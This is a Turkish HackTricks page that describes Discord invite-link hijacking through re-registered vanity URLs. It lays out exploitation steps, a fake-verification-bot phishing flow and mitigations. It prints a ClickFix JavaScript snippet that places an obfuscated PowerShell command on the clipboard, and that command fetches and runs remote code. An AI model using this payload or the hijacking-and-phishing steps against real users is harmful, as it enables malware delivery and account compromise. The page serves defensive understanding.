# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Discord Davet Bağlantısı Ele Geçirme

{{#include ../../banners/hacktricks-training.md}}

Discord davet bağlantısı ele geçirme, özel kişiselleştirilmiş bağlantıların yeniden kullanılmasına ilişkin kuralları kötüye kullanır: süresi dolmuş geçici bir davet kodu veya yalnızca küçük harf ve rakamlardan oluşan, silinmiş kalıcı bir kod, Seviye 3 takviyeli bir sunucuda kişiselleştirilmiş bağlantı olarak kaydedilebilir. Özgün sunucusu Seviye 3 takviyesini kaybettiğinde de özel kişiselleştirilmiş bağlantı kullanılabilir hâle gelebilir; büyük harf içeren geçici bir davet için saldırgan, normal davet bağlantısı hâlâ etkinken küçük harfli kişiselleştirilmiş biçimi önceden kaydedebilir, ancak yönlendirme yalnızca davetin süresi dolduktan sonra başlar.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Davet Türleri ve Ele Geçirilme Riski

Gözlemlenen risk, davet türüne göre değişir:<sup>[[1]](#references)[[2]](#references)</sup>

| Davet Türü           | Ele geçirilebilir mi? | Koşul / Açıklamalar                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Geçici Davet Bağlantısı | ✅          | Süresi dolduktan sonra kod kullanılabilir hâle gelir ve takviyeli bir sunucu tarafından kişiselleştirilmiş URL olarak yeniden kaydedilebilir. |
| Kalıcı Davet Bağlantısı | ⚠️          | Silinmişse ve yalnızca küçük harflerden ve rakamlardan oluşuyorsa kod yeniden kullanılabilir hâle gelebilir.        |
| Özel Kişiselleştirilmiş Bağlantı    | ✅          | Özgün sunucu Seviye 3 takviyesini kaybederse, kişiselleştirilmiş davet bağlantısı yeni kayıtlar için kullanılabilir hâle gelir.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>İstismar adımları

1. Keşif
   - Davet bağlantısı örüntüsü `discord.gg/{code}` veya `discord.com/invite/{code}` ile eşleşen bağlantılar için herkese açık kaynakları (forumlar, sosyal medya, Telegram kanalları) izleyin.<sup>[[1]](#references)</sup>
   - İlgilenilen davet kodlarını (geçici veya kişiselleştirilmiş) toplayın.<sup>[[1]](#references)</sup>
2. Önceden Kayıt
   - Seviye 3 takviye ayrıcalıklarına sahip bir Discord sunucusu oluşturun veya mevcut bir sunucuyu kullanın.<sup>[[1]](#references)[[2]](#references)</sup>
   - **Sunucu Ayarları → Kişiselleştirilmiş URL** bölümünde hedef davet kodunu atamayı deneyin. Kabul edilirse kod kötü amaçlı sunucu tarafından ayrılmış olur.<sup>[[1]](#references)</sup>
3. Ele Geçirmeyi Etkinleştirme
   - Geçici davetlerde, özgün davetin süresi dolana kadar bekleyin (veya kaynağı kontrol ediyorsanız daveti elle silin).<sup>[[1]](#references)</sup>
   - Büyük harf içeren kodlarda küçük harfli sürüm hemen alınabilir, ancak yönlendirme yalnızca süresi dolduktan sonra etkinleşir.<sup>[[1]](#references)</sup>
4. Sessiz Yönlendirme
   - Eski bağlantıyı ziyaret eden kullanıcılar, ele geçirme etkinleştirildiğinde kesintisiz biçimde saldırganın kontrolündeki sunucuya yönlendirilir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Discord Sunucusu Üzerinden Kimlik Avı Akışı

1. Sunucu kanallarını, yalnızca **#verify** kanalının görünür olacağı şekilde kısıtlayın.<sup>[[1]](#references)</sup>
2. Yeni gelenlerden OAuth2 aracılığıyla doğrulama yapmalarını istemek için bir bot dağıtın (ör. **Safeguard#0786**).<sup>[[1]](#references)</sup>
3. Bot, CAPTCHA veya doğrulama adımı görünümü altında kullanıcıları bir kimlik avı sitesine (ör. `captchaguard.me`) yönlendirir.<sup>[[1]](#references)</sup>
4. **ClickFix** kullanıcı deneyimi hilesini uygulayın:<sup>[[1]](#references)</sup>
   - Bozuk bir CAPTCHA mesajı görüntüleyin.
   - Kullanıcılara **Win+R** iletişim kutusunu açmalarını, önceden yüklenmiş bir PowerShell komutunu yapıştırmalarını ve Enter tuşuna basmalarını söyleyin.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>ClickFix Pano Enjeksiyonu Örneği

Kampanya, panoya kötü amaçlı bir PowerShell komutu kopyalamak için JavaScript kullandı:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Bu yaklaşım, doğrudan dosya indirmeyi önler ve kullanıcıların şüphesini azaltmak için tanıdık arayüz öğelerinden yararlanır.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Azaltıcı önlemler

- Kalıcı davet bağlantılarını tercih edin ve kodda en az bir büyük harf bulunduğundan emin olun; büyük harf içeren silinmiş kalıcı kodlar özel davet bağlantısı olarak yeniden kullanılamaz.<sup>[[1]](#references)</sup>
- Davet kodlarını düzenli olarak yenileyin ve eski bağlantıları iptal edin.
- Discord sunucusunun sunucu yükseltme durumunu ve özel URL alımlarını izleyin.<sup>[[1]](#references)[[2]](#references)</sup>
- Kullanıcılara sunucunun gerçekliğini doğrulamayı ve panoya yapıştırılan komutları çalıştırmaktan kaçınmayı öğretin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Güvenden Tehdide: Çok Aşamalı Kötü Amaçlı Yazılım Dağıtımında Kullanılan Ele Geçirilmiş Discord Davetleri](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Özel Davet Bağlantısı – Discord Desteği](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
